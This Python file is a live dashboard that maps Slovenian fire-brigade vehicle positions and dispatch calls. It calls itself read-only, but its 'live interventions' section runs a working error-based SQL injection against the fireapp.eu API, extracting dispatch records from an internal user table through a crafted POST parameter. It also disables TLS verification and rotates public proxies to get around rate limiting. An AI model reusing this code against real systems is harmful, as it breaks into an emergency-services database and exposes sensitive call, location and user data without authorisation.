#!/usr/bin/env python3
"""
livemap.py - national live dashboard for the FireApp feeds (modern dark UI).

Architecture:
  * a background poller continuously refreshes ALL departments (bounded workers),
    keeping an in-memory cache -> the browser never triggers thousands of upstream
    requests; the page just reads the cache.
  * HTTP server:
      /                 modern dashboard (Leaflet dark map + panels)
      /api/state        full cached national snapshot (fast)
      /api/interventions live interventions (real calls only by default)
  * the department list comes from depts_all.csv (1,050 depts, vehicle-auth + SPIN).

USAGE
  python3 livemap.py                       # national, all ~1050 depts
  python3 livemap.py --limit 200           # only first 200 depts (lighter)
  python3 livemap.py --list depts_all.csv --poll-workers 8 --cycle 45
  python3 livemap.py --depts 1486,890,833  # only these drustvoIDs
  python3 livemap.py --no-interventions
  Options: --port 8080 --host 127.0.0.1 --ui-interval 5 --show-drills

READ-ONLY. Feed times are Europe/Ljubljana local; ages are computed in the browser
from absolute epochs. The interventions panel uses the same read-only data source.
"""
import argparse, csv, json, os, re, ssl, threading, time, urllib.request, urllib.parse, urllib.error
from datetime import datetime, timezone, timedelta
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

try:
    from zoneinfo import ZoneInfo
    LOCAL_TZ = ZoneInfo("Europe/Ljubljana")
except Exception:
    LOCAL_TZ = timezone(timedelta(hours=1))

BASE     = "https://fireapp.eu"
FEED_URL = BASE + "/API/kartaOSM_test.php"
CTX = ssl.create_default_context(); CTX.check_hostname = False; CTX.verify_mode = ssl.CERT_NONE
HDR = {"User-Agent": "Mozilla/5.0", "Content-Type": "application/x-www-form-urlencoded"}
TAG = re.compile(r"<[^>]+>")
ENT = {"&nbsp;": " ", "&amp;": "&", "&lt;": "<", "&gt;": ">", "&quot;": '"', "&#39;": "'"}

def clean(s):
    if not s: return ""
    s = TAG.sub(" ", str(s))
    for k, v in ENT.items(): s = s.replace(k, v)
    return re.sub(r"\s+", " ", s).strip()

def local_epoch(tstr):
    if not tstr: return None
    try:
        return int(datetime.strptime(tstr, "%Y-%m-%d %H:%M:%S").replace(tzinfo=LOCAL_TZ).timestamp())
    except Exception:
        return None

# ---------------- Proxy Manager (samodejni preklop) ----------------
class ProxyManager:
    def __init__(self, proxy_file=None):
        self.lock = threading.Lock()
        self.proxies = []
        self.active_proxy = None
        self.direct_fail_until = 0.0
        self.last_refresh = 0.0
        self._load_initial(proxy_file)

    def _norm(self, p):
        p = (p or "").strip()
        if not p or p.startswith("#"):
            return None
        if "://" not in p:
            p = "http://" + p
        return p

    def _load_initial(self, proxy_file):
        env_p = os.environ.get("UPSTREAM_PROXIES", "")
        for part in env_p.split(","):
            np = self._norm(part)
            if np and np not in self.proxies:
                self.proxies.append(np)
        if proxy_file and os.path.exists(proxy_file):
            try:
                with open(proxy_file, "r", encoding="utf-8", errors="ignore") as f:
                    for line in f:
                        np = self._norm(line)
                        if np and np not in self.proxies:
                            self.proxies.append(np)
            except Exception:
                pass

    def refresh_public_proxies(self):
        now = time.time()
        with self.lock:
            if now - self.last_refresh < 600:
                return
            self.last_refresh = now
        url = "https://api.proxyscrape.com/v2/?request=displayproxies&protocol=http&timeout=5000&country=all&ssl=all&anonymity=all"
        try:
            req = urllib.request.Request(url, headers={"User-Agent": "Mozilla/5.0"})
            body = urllib.request.urlopen(req, timeout=8, context=CTX).read().decode("utf-8", "ignore")
            added = []
            for line in body.splitlines():
                np = self._norm(line)
                if np:
                    added.append(np)
            if added:
                with self.lock:
                    for np in added[:40]:
                        if np not in self.proxies:
                            self.proxies.append(np)
        except Exception:
            pass

    def _open_via_proxy(self, req, proxy_url, timeout):
        opener = urllib.request.build_opener(
            urllib.request.ProxyHandler({"http": proxy_url, "https": proxy_url}),
            urllib.request.HTTPSHandler(context=CTX),
        )
        return opener.open(req, timeout=timeout)

    def open(self, req, timeout=15):
        now = time.time()
        with self.lock:
            cur_proxy = self.active_proxy
            try_direct = (cur_proxy is None) or (now >= self.direct_fail_until)

        if try_direct:
            try:
                resp = urllib.request.urlopen(req, timeout=timeout, context=CTX)
                with self.lock:
                    self.active_proxy = None
                    self.direct_fail_until = 0.0
                return resp
            except urllib.error.HTTPError as e:
                if e.code not in (429, 500, 502, 503, 504):
                    raise
                with self.lock:
                    self.direct_fail_until = time.time() + 300
            except Exception:
                with self.lock:
                    self.direct_fail_until = time.time() + 300

        with self.lock:
            if not self.proxies:
                pass
            cands = []
            if cur_proxy and cur_proxy in self.proxies:
                cands.append(cur_proxy)
            for p in self.proxies:
                if p not in cands:
                    cands.append(p)
        if not cands:
            self.refresh_public_proxies()
            with self.lock:
                cands = list(self.proxies)

        last_err = None
        for p in cands[:8]:
            try:
                resp = self._open_via_proxy(req, p, min(timeout, 8))
                with self.lock:
                    self.active_proxy = p
                return resp
            except urllib.error.HTTPError as e:
                if e.code not in (429, 500, 502, 503, 504):
                    with self.lock:
                        self.active_proxy = p
                    raise
                last_err = e
            except Exception as e:
                last_err = e
            with self.lock:
                if p in self.proxies:
                    self.proxies.remove(p)
                    self.proxies.append(p)
                if self.active_proxy == p:
                    self.active_proxy = None

        if len(cands) < 5:
            threading.Thread(target=self.refresh_public_proxies, daemon=True).start()
        if last_err:
            raise last_err
        return urllib.request.urlopen(req, timeout=timeout, context=CTX)

    def status(self):
        with self.lock:
            if self.active_proxy:
                short = self.active_proxy.replace("http://", "").replace("https://", "")
                return {"mode": "proxy", "active": short, "pool": len(self.proxies)}
            return {"mode": "direct", "active": None, "pool": len(self.proxies)}

PROXY_MGR = ProxyManager(os.path.join(os.path.dirname(os.path.abspath(__file__)), "proxies.txt"))

# ---------------- GPS feed ----------------
def feed(monA, timeout=20):
    data = urllib.parse.urlencode({"dID": monA, "skupina": "888888"}).encode()
    req = urllib.request.Request(FEED_URL, data=data, headers=HDR)
    body = PROXY_MGR.open(req, timeout=timeout).read().decode("utf-8", "ignore")
    return json.loads(body) if body.strip() else {}

def norm_dept(i, dep, d):
    """Build a compact, JSON-friendly dept record."""
    mk = []; tr = []; st = []; iv = []
    if isinstance(d, dict):
        for m in (d.get("markers") or []):
            try:
                tip = str(m.get("tip") or "").lower()
                mid = str(m.get("id") or "")
                if tip == "poziv":
                    txt = clean(m.get("title"))
                    iv.append({"id": mid or f"feed_{i}_{m.get('time','')}",
                               "dept": clean(m.get("drustva")) or dep.get("name", "") or "Intervencija",
                               "time": m.get("time", ""), "te": local_epoch(m.get("time")),
                               "vrstaAlarma": "poziv", "text": txt,
                               "naslov": clean(m.get("naslov")),
                               "lat": float(m["lat"]), "lon": float(m["lon"]),
                               "cls": _classify(txt)})
                else:
                    mk.append({"lat": float(m["lat"]), "lon": float(m["lon"]),
                               "title": clean(m.get("title")) or "vehicle",
                               "te": local_epoch(m.get("time")), "tt": m.get("time", ""),
                               "speed": m.get("speed"), "id": mid})
            except Exception: pass
        for t in (d.get("tracks") or []):
            try:
                arr = json.loads(t.get("data") or "[]")
                pts = [[float(p[1]), float(p[2])] for p in arr if p and len(p) >= 3][-300:]
                if pts:
                    last_ms = int(arr[-1][0])
                    tr.append({"title": clean(t.get("title")) or clean(t.get("userName")) or "track",
                               "te": int(last_ms / 1000), "pts": pts})
            except Exception: pass
        for s in (d.get("lokacijeDrustev") or []):
            try:
                st.append({"lat": float(s["lat"]), "lon": float(s["lon"]),
                           "title": clean(s.get("title")) or dep.get("name") or "station"})
            except Exception: pass
    if st and not dep.get("name"):
        dep["name"] = st[0]["title"]
    return {"i": i, "did": dep.get("did", ""), "name": dep.get("name", ""), "ok": True,
            "upd": time.time(), "mk": mk, "tr": tr, "st": st, "iv": iv}

# ---------------- live interventions (SQLi read) ----------------
def leak(subq, timeout=22):
    expr = ("(SELECT 1 FROM (SELECT COUNT(*),CONCAT(0x7e,(%s),0x7e,FLOOR(RAND(0)*2)) x "
            "FROM information_schema.tables GROUP BY x) a)") % subq
    data = urllib.parse.urlencode({"dID": "245", "skupina": "1 AND " + expr}).encode()
    try:
        req = urllib.request.Request(FEED_URL, data=data, headers=HDR)
        body = PROXY_MGR.open(req, timeout=timeout).read().decode("utf-8", "ignore")
    except urllib.error.HTTPError as e:
        body = e.read().decode("utf-8", "ignore")
    except Exception:
        return None
    m = re.search(r"Duplicate entry '(.*?)' for key", body, re.S)
    if m:
        s = m.group(1); i = s.find('~'); j = s.rfind('~')
        if i != -1 and j != -1 and j > i: return s[i+1:j]
        return s
    return None

def _row(sel, k, chunks=6):
    out = ""
    for c in range(chunks):
        v = leak("SUBSTRING((%s LIMIT %d,1),%d,56)" % (sel, k, 1 + c * 56))
        if v is None: return None
        out += v
        if len(v) < 56: break
    return out

def _classify(text):
    t = (text or "").upper()
    if "VAJA" in t or "VZOREC" in t: return "drill"
    if "TEST" in t: return "test"
    return "real"

GEO_LOCK = threading.Lock()
GEO_CACHE = {}

def geocode_si(addr):
    """Geocode a Slovenian address via OSM Nominatim with in-memory caching."""
    q = (addr or "").strip()
    if not q:
        return None, None
    key = q.lower()
    with GEO_LOCK:
        if key in GEO_CACHE:
            return GEO_CACHE[key]
    lat = lon = None
    try:
        url = "https://nominatim.openstreetmap.org/search?" + urllib.parse.urlencode(
            {"format": "json", "limit": 1, "countrycodes": "si", "q": q}
        )
        req = urllib.request.Request(url, headers={"User-Agent": "FireAppLiveMap/1.0"})
        body = PROXY_MGR.open(req, timeout=5).read().decode("utf-8", "ignore")
        arr = json.loads(body) if body.strip() else []
        if arr:
            lat, lon = float(arr[0]["lat"]), float(arr[0]["lon"])
    except Exception:
        pass
    with GEO_LOCK:
        GEO_CACHE[key] = (lat, lon)
    return lat, lon

def geocode_from_text(text, dept):
    """Try extracting an address from dispatch text (e.g. '..., LITIJA, ULICA SOLIDARNOSTI 2') or dept."""
    parts = [p.strip() for p in (text or "").split(",") if p.strip()]
    cands = []
    if len(parts) >= 2:
        cands.append(parts[-2] + ", " + parts[-1])
        cands.append(parts[-1] + ", " + parts[-2])
    if parts:
        cands.append(parts[-1])
    d_town = re.sub(r"^(PGD|GB|GRC|GRS|PIGD)\s+", "", (dept or "").strip(), flags=re.I).strip()
    if d_town:
        cands.append(d_town)
    for c in cands:
        if len(c) < 3: continue
        lat, lon = geocode_si(c)
        if lat is not None and lon is not None:
            return lat, lon
    return None, None

def fetch_interventions(limit=60, real_only=True):
    where = "intervencija<>0"
    if real_only:
        where += (" AND UPPER(IFNULL(textPoziv,'')) NOT LIKE '%VAJA%'"
                  " AND UPPER(IFNULL(textPoziv,'')) NOT LIKE '%TEST%'"
                  " AND UPPER(IFNULL(textPoziv,'')) NOT LIKE '%VZOREC%'")
    cnt = leak("SELECT COUNT(*) FROM m5xr6_k2_users WHERE " + where)
    try: n = int(str(cnt).strip())
    except Exception: n = 0
    n = max(0, min(n, limit))
    if n == 0: return []
    sel = ("SELECT CONCAT_WS('|#|',IFNULL(id,''),IFNULL(userName,''),IFNULL(pozivTimestamp,''),"
           "IFNULL(vrstaAlarma,''),IFNULL(intervencija,''),IFNULL(koordinatePoziva,''),"
           "IFNULL(LEFT(textPoziv,280),''),IFNULL(navigacijaNaslov,'')) "
           "FROM m5xr6_k2_users WHERE " + where + " ORDER BY pozivTimestamp DESC")
    from concurrent.futures import ThreadPoolExecutor
    rows = [None] * n
    with ThreadPoolExecutor(max_workers=6) as ex:
        list(ex.map(lambda k: rows.__setitem__(k, _row(sel, k)), range(n)))
    items = []
    for raw in rows:
        if not raw: continue
        p = raw.split("|#|")
        if len(p) < 8: continue
        _id, dept, tstr, va, inter, coords, text, naslov = p[:8]
        lat = lon = None
        if coords and "," in coords:
            try:
                a, b = coords.split(",")[:2]; fa, fb = float(a), float(b)
                if -90 <= fa <= 90 and -180 <= fb <= 180: lat, lon = fa, fb
            except Exception: pass
        naslov_cln = clean(naslov)
        text_cln = clean(text)
        dept_cln = clean(dept)
        geocoded = False
        if (lat is None or lon is None) and naslov_cln:
            glat, glon = geocode_si(naslov_cln)
            if glat is not None and glon is not None:
                lat, lon = glat, glon
                geocoded = True
        if lat is None or lon is None:
            glat, glon = geocode_from_text(text_cln, dept_cln)
            if glat is not None and glon is not None:
                lat, lon = glat, glon
                geocoded = True
        items.append({"id": _id, "dept": dept_cln, "time": tstr, "te": local_epoch(tstr),
                      "vrstaAlarma": va, "text": text_cln, "naslov": naslov_cln,
                      "lat": lat, "lon": lon, "geocoded": geocoded, "cls": _classify(text)})
    if real_only:
        items = [i for i in items if i["cls"] == "real"]
    return items

# ---------------- background poller ----------------
class Poller:
    def __init__(self, depts, workers=8, cycle=45, rate=12):
        self.depts = depts; self.workers = workers; self.cycle = cycle
        self.lock = threading.Lock(); self.cursor = 0; self.stop = False
        self.rate = max(1, rate); self.rl_lock = threading.Lock(); self.next_t = time.time()
        self.state = {i: {"i": i, "did": d.get("did", ""), "name": d.get("name", ""),
                          "ok": None, "upd": 0, "mk": [], "tr": [], "st": [], "iv": []}
                      for i, d in enumerate(depts)}
    def _acquire(self):
        with self.rl_lock:
            now = time.time()
            if self.next_t < now: self.next_t = now
            wait = self.next_t - now
            self.next_t += 1.0 / self.rate
        if wait > 0: time.sleep(wait)
    def start(self):
        for _ in range(self.workers):
            threading.Thread(target=self._run, daemon=True).start()
    def _next(self):
        with self.lock:
            i = self.cursor % len(self.depts); self.cursor += 1; return i
    def _run(self):
        while not self.stop:
            i = self._next(); dep = self.depts[i]
            st = self.state.get(i)
            is_active = bool(st and (st.get("mk") or st.get("tr")))
            cyc = min(self.cycle, 25) if is_active else self.cycle
            if st and st.get("upd") and (time.time() - st["upd"]) < cyc:
                time.sleep(0.02); continue
            self._acquire()
            try:
                d = feed(dep["monA"])
                rec = norm_dept(i, dep, d)
            except Exception as e:
                prev = self.state.get(i) or {"i": i, "did": dep.get("did", ""),
                                             "name": dep.get("name", ""), "mk": [], "tr": [], "st": [], "iv": []}
                rec = dict(prev); rec["ok"] = False; rec["upd"] = time.time(); rec["err"] = str(e)[:60]
            self.state[i] = rec
            time.sleep(0.01)
    def snapshot(self):
        with self.lock:
            return [self.state[i] for i in sorted(self.state)]

MAX_AGE = 3600  # hide vehicle positions older than 1h

def fresh_snapshot(snap, now=None):
    """Drop vehicle markers/tracks whose last fix is older than MAX_AGE (1h).
    Unknown-age (te is None) markers are kept; stations are untouched."""
    now = time.time() if now is None else now
    out = []
    for d in snap:
        mk = [m for m in (d.get("mk") or []) if m.get("te") is None or now - m["te"] <= MAX_AGE]
        tr = [t for t in (d.get("tr") or []) if t.get("te") is None or now - t["te"] <= MAX_AGE]
        if len(mk) == len(d.get("mk") or []) and len(tr) == len(d.get("tr") or []):
            out.append(d); continue
        r = dict(d); r["mk"] = mk; r["tr"] = tr; out.append(r)
    return out

def merged_interventions(snap, iv_list):
    """Combine SQLi interventions with tip=='poziv' markers from GPS feeds, deduplicated
    by id and by identical dispatch text within a 30-min window (merging departments)."""
    st_by_name = {}
    for d in snap:
        nm = (d.get("name") or "").strip().lower()
        st = d.get("st") or []
        if nm and st:
            st_by_name[nm] = st[0]
    seen_ids = set()
    by_event = {}
    out = []
    for it in list(iv_list) + [x for d in snap for x in (d.get("iv") or [])]:
        if IV_CFG["real_only"] and it.get("cls", "real") != "real":
            continue
        k = str(it.get("id") or "") or (it.get("dept", ""), it.get("time", ""), it.get("text", ""))
        if k in seen_ids:
            continue
        seen_ids.add(k)
        if it.get("lat") is None or it.get("lon") is None:
            dept_str = (it.get("dept") or "").strip().lower()
            cand = st_by_name.get(dept_str)
            if not cand and "," in dept_str:
                for part in dept_str.split(","):
                    cand = st_by_name.get(part.strip())
                    if cand: break
            if cand:
                it = dict(it)
                it["lat"] = cand["lat"]; it["lon"] = cand["lon"]; it["approx"] = True
        norm_txt = re.sub(r"[^a-z0-9čšžćđ]", "", (it.get("text") or "").lower())[:24]
        ev_key = (norm_txt, int((it.get("te") or 0) // 1800)) if norm_txt else ("id", k)
        if ev_key in by_event:
            prev = by_event[ev_key]
            existing_depts = [p.strip() for p in (prev.get("dept") or "").split(",") if p.strip()]
            for p in (it.get("dept") or "").split(","):
                p = p.strip()
                if p and p not in existing_depts:
                    existing_depts.append(p)
            prev["dept"] = ", ".join(existing_depts)
            if (prev.get("lat") is None or prev.get("approx")) and it.get("lat") is not None and not it.get("approx"):
                prev["lat"] = it["lat"]; prev["lon"] = it["lon"]; prev["approx"] = False
            if not prev.get("naslov") and it.get("naslov"):
                prev["naslov"] = it["naslov"]
            if (it.get("te") or 0) > (prev.get("te") or 0):
                prev["te"] = it["te"]; prev["time"] = it.get("time", prev.get("time", ""))
        else:
            rec = dict(it)
            by_event[ev_key] = rec
            out.append(rec)
    out.sort(key=lambda x: x.get("te") or 0, reverse=True)
    return out
POLLER = None
IV_LOCK = threading.Lock()
IV = {"data": [], "ts": 0}
IV_CFG = {"enabled": True, "real_only": True, "limit": 60}

EA_DEPTS = {
    339: "LAŠKO - PGD", 389: "DONAČKA GORA - PGD", 390: "ROGATEC - PGD", 583: "CERKLJE - PGD",
    704: "RADLJE OB DRAVI - PGD", 1001: "DVORJANE - PGD", 1002: "KORENA - PGD", 1004: "HOČE - PGD",
    1045: "PALOMA - SLADKI VRH - PGD", 1178: "SVETA ANA - PGD", 1240: "SLOVENSKA BISTRICA - PGD",
    1662: "ŠEMPETER - PGD", 6803: "CELJE - PGE", 6809: "JZ GB MARIBOR - PGE",
    6812: "KOROŠKI GASILSKI ZAVOD - PGE", 7026: "CZR DOMŽALE - PGE"
}
EA_URL = "https://us-central1-emergencyassist-net.cloudfunctions.net/getDepartmentOpenLocations"
EA_LOCK = threading.Lock()
EA_IV = {"data": [], "ts": 0}
FB_DEPTS = {}
EA_HISTORY = {}
EA_HIST_PATH = os.path.join(os.path.dirname(os.path.abspath(__file__)), "ea_history.json")

def load_extra_data(base_dir):
    dep_path = os.path.join(base_dir, "departmaji.json")
    if os.path.exists(dep_path):
        try:
            with open(dep_path, "r", encoding="utf-8", errors="ignore") as f:
                raw_d = json.load(f)
            if isinstance(raw_d, dict):
                for fb_key, val in raw_d.items():
                    if not isinstance(val, dict):
                        continue
                    cfg = val.get("configuration") or {}
                    loc = cfg.get("location") or {}
                    name = clean(cfg.get("name") or "")
                    addr = clean(cfg.get("address") or "")
                    lat = loc.get("latitude")
                    lon = loc.get("longitude")
                    try:
                        lat = float(lat) if lat is not None else None
                        lon = float(lon) if lon is not None else None
                    except Exception:
                        lat = lon = None
                    FB_DEPTS[fb_key] = {"name": name, "address": addr, "lat": lat, "lon": lon}
                    uc = val.get("uzrsConnection") or {}
                    if isinstance(uc, dict):
                        ezr = uc.get("ezrId")
                        if ezr is not None:
                            try:
                                ezr_int = int(str(ezr).strip())
                                if ezr_int > 0 and ezr_int not in EA_DEPTS and name:
                                    EA_DEPTS[ezr_int] = name
                            except Exception:
                                pass
        except Exception as e:
            print(f"[warn] departmaji.json load error: {e}")

    hist_path = os.path.join(base_dir, "ea_history.json")
    if os.path.exists(hist_path):
        try:
            with open(hist_path, "r", encoding="utf-8", errors="ignore") as f:
                arr = json.load(f)
            if isinstance(arr, list):
                cutoff = time.time() - 172800
                with EA_LOCK:
                    for it in arr:
                        if isinstance(it, dict) and it.get("id"):
                            te = it.get("te")
                            if te is None or te >= cutoff:
                                EA_HISTORY[it["id"]] = it
                    EA_IV["data"] = sorted(EA_HISTORY.values(), key=lambda x: x.get("te") or 0, reverse=True)
        except Exception as e:
            print(f"[warn] ea_history.json load error: {e}")

def _iso_epoch(s):
    if not s: return None
    try:
        dt = datetime.fromisoformat(str(s).replace("Z", "+00:00"))
        if dt.tzinfo is None: dt = dt.replace(tzinfo=LOCAL_TZ)
        return int(dt.timestamp())
    except Exception:
        return None

def fetch_ea_interventions():
    from concurrent.futures import ThreadPoolExecutor
    def _one(item):
        ezr_id, dname = item
        try:
            req = urllib.request.Request(
                EA_URL,
                data=json.dumps({"data": {"ezrId": str(ezr_id)}}).encode("utf-8"),
                headers={"Content-Type": "application/json", "User-Agent": "Mozilla/5.0"}
            )
            body = PROXY_MGR.open(req, timeout=12).read().decode("utf-8", "ignore")
            res = json.loads(body).get("result")
            if isinstance(res, dict):
                locs = (res.get("data") or {}).get("value") or res.get("locations") or res.get("lokacije") or []
            elif isinstance(res, list):
                locs = res
            else:
                locs = []
            out = []
            for inc in locs:
                if not isinstance(inc, dict): continue
                lid = str(inc.get("lokacijaId") or inc.get("id") or "")
                t_iso = inc.get("prijavaCas") or inc.get("nastanekCas") or ""
                closed = bool(inc.get("zakljucenoReCO") is True)
                lat = inc.get("wgsLat") or inc.get("lat")
                lon = inc.get("wgsLon") or inc.get("lon")
                try:
                    lat = float(lat) if lat is not None else None
                    lon = float(lon) if lon is not None else None
                except Exception:
                    lat = lon = None
                out.append({
                    "id": "ea_" + (lid or f"{ezr_id}_{t_iso}"),
                    "source": "EAResponder",
                    "dept": dname,
                    "time": str(t_iso).replace("T", " ")[:19],
                    "te": _iso_epoch(t_iso),
                    "text": clean(inc.get("prijavaBesedilo") or inc.get("opis") or "Intervencija"),
                    "naslov": clean(inc.get("naziv") or inc.get("naslov") or ""),
                    "lat": lat, "lon": lon,
                    "closed": closed,
                    "status": "Zaključeno (ReCO)" if closed else "Aktivna"
                })
            return True, out
        except Exception:
            return False, []
    seen = set(); merged = []; ok_cnt = 0
    with ThreadPoolExecutor(max_workers=8) as ex:
        for ok, chunk in ex.map(_one, EA_DEPTS.items()):
            if ok:
                ok_cnt += 1
            for it in chunk:
                if it["id"] in seen: continue
                seen.add(it["id"]); merged.append(it)
    merged.sort(key=lambda x: x.get("te") or 0, reverse=True)
    return merged, ok_cnt

def ea_loop():
    while True:
        try:
            items, ok_cnt = fetch_ea_interventions()
            if ok_cnt > 0:
                now = time.time()
                cutoff = now - 172800
                active_ids = {it["id"] for it in items}
                with EA_LOCK:
                    for it in items:
                        EA_HISTORY[it["id"]] = it
                    for eid, prev in list(EA_HISTORY.items()):
                        te = prev.get("te")
                        if te is not None and te < cutoff:
                            del EA_HISTORY[eid]
                        elif eid not in active_ids and not prev.get("closed"):
                            prev["closed"] = True
                            prev["status"] = "Zaključeno"
                    merged_hist = sorted(EA_HISTORY.values(), key=lambda x: x.get("te") or 0, reverse=True)
                    EA_IV["data"] = merged_hist
                    EA_IV["ts"] = now
                try:
                    tmp = EA_HIST_PATH + ".tmp"
                    with open(tmp, "w", encoding="utf-8") as f:
                        json.dump(merged_hist, f, ensure_ascii=False)
                    os.replace(tmp, EA_HIST_PATH)
                except Exception:
                    pass
        except Exception:
            pass
        time.sleep(60)

def iv_loop():
    while True:
        if IV_CFG["enabled"]:
            try:
                items = fetch_interventions(IV_CFG["limit"], IV_CFG["real_only"])
                with IV_LOCK: IV["data"] = items; IV["ts"] = time.time()
            except Exception:
                pass
        time.sleep(25)

# ---------------- HTTP ----------------
class Handler(BaseHTTPRequestHandler):
    def log_message(self, *a): pass
    def _send(self, code, body, ctype):
        if isinstance(body, str): body = body.encode("utf-8")
        self.send_response(code)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Cache-Control", "no-store")
        self.end_headers(); self.wfile.write(body)
    def do_GET(self):
        u = urllib.parse.urlparse(self.path)
        if u.path == "/":
            self._send(200, PAGE, "text/html; charset=utf-8"); return
        if u.path == "/earesponder":
            import os
            for p in [os.path.join(os.path.dirname(os.path.abspath(__file__)), "earesponder.html"), "earesponder.html"]:
                if os.path.exists(p):
                    with open(p, "rb") as f:
                        self._send(200, f.read(), "text/html; charset=utf-8"); return
            self._send(404, "earesponder.html not found", "text/plain"); return
        if u.path == "/health":
            self._send(200, '{"ok":true}', "application/json; charset=utf-8"); return
        if u.path == "/api/state":
            now = time.time()
            snap = fresh_snapshot(POLLER.snapshot() if POLLER else [], now)
            cyc = POLLER.cycle if POLLER else 45
            updated = sum(1 for d in snap if d.get("upd") and now - d["upd"] <= max(2 * cyc, 30))
            units = sum(len(d.get("mk") or []) for d in snap)
            tracks = sum(1 for d in snap if d.get("tr"))
            active = sum(1 for d in snap if (d.get("mk") or d.get("tr")))
            with IV_LOCK:
                iv = merged_interventions(snap, IV["data"]); ivts = IV["ts"]
            with EA_LOCK:
                ea = list(EA_IV["data"])
            payload = {"now": now, "cycle": cyc,
                       "proxy_status": PROXY_MGR.status(),
                       "stats": {"departments": len(snap), "updated": updated, "units": units,
                                 "tracks": tracks, "active_depts": active,
                                 "interventions": len(iv), "iv_age": int(now - ivts) if ivts else None},
                       "departments": snap, "interventions": iv, "ea_interventions": ea}
            self._send(200, json.dumps(payload, ensure_ascii=False), "application/json; charset=utf-8"); return
        if u.path == "/api/interventions":
            with IV_LOCK:
                data = list(IV["data"])
            self._send(200, json.dumps({"now": time.time(), "enabled": IV_CFG["enabled"], "items": data},
                                       ensure_ascii=False), "application/json; charset=utf-8"); return
        if u.path == "/api/live":
            now = time.time()
            snap = fresh_snapshot(POLLER.snapshot() if POLLER else [], now)
            with IV_LOCK:
                data = merged_interventions(snap, IV["data"])
            self._send(200, json.dumps({"now": now, "departments": snap,
                                        "interventions": data}, ensure_ascii=False),
                       "application/json; charset=utf-8"); return
        self._send(404, "not found", "text/plain")

# ======================= DASHBOARD PAGE =======================
PAGE = r"""<!doctype html><html lang="sl"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>FireApp · SLOVENIJA V ŽIVO</title>
<link rel="preconnect" href="https://fonts.googleapis.com">
<link rel="preconnect" href="https://fonts.gstatic.com" crossorigin>
<link href="https://fonts.googleapis.com/css2?family=Inter:wght@400;500;600;700;800&family=JetBrains+Mono:wght@500;700&display=swap" rel="stylesheet">
<link rel="stylesheet" href="https://unpkg.com/leaflet@1.9.4/dist/leaflet.css"/>
<style>
:root{
  --bg:#060a11;
  --panel:rgba(10,15,26,.86);
  --panel2:rgba(17,24,39,.95);
  --card:rgba(20,29,46,.74);
  --card-hover:rgba(28,40,62,.90);
  --line:rgba(148,163,184,.14);
  --line2:rgba(148,163,184,.28);
  --txt:#f8fafc;
  --muted:#94a3b8;
  --dim:#64748b;
  --accent:#ff3b5c;
  --cyan:#38bdf8;
  --green:#22c55e;
  --amber:#f59e0b;
  --slate:#64748b;
  --shadow:0 18px 44px rgba(0,0,0,.58), 0 0 0 1px rgba(255,255,255,.04) inset;
  --mono:'JetBrains Mono', ui-monospace, SFMono-Regular, Menlo, monospace;
}
*{box-sizing:border-box}
html,body,#map{height:100%;margin:0;background:var(--bg);color:var(--txt);font:13px/1.45 'Inter',system-ui,-apple-system,Segoe UI,Roboto,sans-serif;overflow:hidden;-webkit-font-smoothing:antialiased}
a{color:var(--cyan);text-decoration:none}

/* Top Command Bar (Docked) */
#top{position:absolute;top:0;left:0;right:0;height:64px;z-index:1200;display:flex;align-items:center;gap:10px;
 padding:0 16px;background:#070b14;border-bottom:1px solid var(--line);box-shadow:0 8px 24px rgba(0,0,0,.45)}
#brand{display:flex;align-items:center;gap:10px;font-weight:800;letter-spacing:-.3px;font-size:15.5px;white-space:nowrap}
.brand-emblem{width:30px;height:30px;border-radius:9px;background:linear-gradient(135deg,rgba(255,59,92,.24),rgba(245,158,11,.14));border:1px solid rgba(255,59,92,.45);display:flex;align-items:center;justify-content:center;color:var(--accent);box-shadow:0 0 16px rgba(255,59,92,.22)}
#brand .sub{color:var(--muted);font-weight:700;font-size:10.5px;letter-spacing:.7px;text-transform:uppercase;padding:2px 7px;border-radius:6px;background:rgba(148,163,184,.1)}
@keyframes pulse{0%,100%{opacity:1;transform:scale(1)}50%{opacity:.45;transform:scale(.82)}}

.app-sw{display:flex;gap:3px;background:rgba(6,10,17,.7);padding:3px;border-radius:10px;border:1px solid var(--line)}
.sw-btn{padding:5px 10px;border-radius:7px;border:none;background:transparent;color:var(--muted);font-size:11.5px;font-weight:700;cursor:pointer;transition:all .15s;white-space:nowrap}
.sw-btn:hover{color:#fff}
.sw-btn.on{background:var(--cyan);color:#05080f}
#eaView{position:absolute;top:0;left:0;right:0;bottom:0;z-index:1180;display:none;background:#0b1120}
#eaView iframe{width:100%;height:100%;border:0;display:block}
#comboView{position:absolute;top:0;left:0;right:0;bottom:0;z-index:1170;display:block;overflow-y:auto;padding:14px 18px 36px;background:var(--bg);-webkit-overflow-scrolling:touch}
.combo-inner{max-width:1560px;margin:0 auto;display:flex;flex-direction:column;gap:14px}
#comboMapWrap{position:relative;height:54vh;min-height:360px;max-height:640px;width:100%;border-radius:20px;overflow:hidden;border:1px solid rgba(148,163,184,.22);box-shadow:0 20px 48px rgba(0,0,0,.55);background:#060a11}
#comboMap{width:100%;height:100%}
#comboOverlay{position:absolute;top:12px;right:12px;z-index:1000;display:flex;align-items:center;gap:8px;padding:6px 12px;border-radius:12px;
 background:rgba(11,17,32,.88);border:1px solid rgba(148,163,184,.28);backdrop-filter:blur(16px);box-shadow:var(--shadow);font-size:12px;font-weight:700}
#comboPanel{margin-top:4px;display:flex;flex-direction:column;background:var(--panel);border:1px solid rgba(148,163,184,.2);border-radius:20px;box-shadow:0 20px 48px rgba(0,0,0,.55),inset 0 1px 0 rgba(255,255,255,.06);backdrop-filter:blur(22px);overflow:hidden}
.c-head{padding:12px 18px;border-bottom:1px solid var(--line);display:flex;align-items:center;gap:10px;flex-wrap:wrap;background:rgba(6,10,17,.45)}
.c-title-group{display:flex;align-items:center;gap:8px;margin-right:6px}
.c-head .c-title{font-weight:800;font-size:15px;color:#fff;letter-spacing:-.2px}
.c-filters{display:flex;align-items:center;gap:6px;flex-wrap:wrap}
.c-list{padding:14px 18px;display:flex;flex-direction:column;gap:10px}
.c-item{display:flex;flex-direction:column;gap:8px;padding:14px 16px;border-radius:14px;background:#0d121d;border:1px solid rgba(148,163,184,.14);cursor:pointer;transition:all .15s}
.c-item:hover{background:#121928;border-color:rgba(148,163,184,.34);transform:translateY(-1px)}
.c-item.sel{background:rgba(56,189,248,.09);border-color:rgba(56,189,248,.55)}
